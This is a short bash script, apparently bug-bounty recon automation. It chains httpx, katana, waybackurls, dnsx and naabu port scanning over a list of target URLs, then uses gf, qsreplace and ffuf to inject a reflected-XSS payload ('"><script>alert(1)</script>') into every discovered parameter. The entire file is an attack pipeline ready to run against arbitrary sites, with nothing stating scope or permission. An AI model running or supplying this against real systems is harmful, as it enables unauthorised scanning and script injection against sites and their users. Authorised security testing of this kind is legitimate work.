#!/bin/bash

cat urls.txt | httpx -o livesubdomains.txt

katana -list livesubdomains.txt >> KatanaResult.txt

cat livesubdomains.txt | waybackurls >> waybackurls.txt

dnsx -l livesubdomains.txt -silent -a -resp-only -o ip.txt

naabu -tp 1000 -l ip.txt >> ipwithports.txt

#cat livesubdomains.txt | nuclei -o nucleiresult.txt

cat livesubdomains.txt | waybackurls | grep -Eo '(https?://[^/?#]+/[^"'"'"']*[?&]([[:alnum:]_]+={1,3}[[:alnum:]_]+)+)' | sort -u >> ok.txt

#waybackurls http://example.com | grep -Eo '(https?://[^/?#]+/[^"'"'"']*[?&]([[:alnum:]_]+={1,3}[[:alnum:]_]+)+)' | sort -u >> ok.txt

gf xss waybackurls.txt | tee xss.txt

cat xss.txt | grep '=' | qsreplace 'xxxxx' | ffuf -w - -u FUZZ -mr 'xxxxx' >> final_xss.txt

cat paramresult.txt | grep '=' | qsreplace '"><script>alert(1)</script>' | ffuf -w - -u FUZZ -mr "<script>alert(1)</script>" >> reflect_200_xss.txt

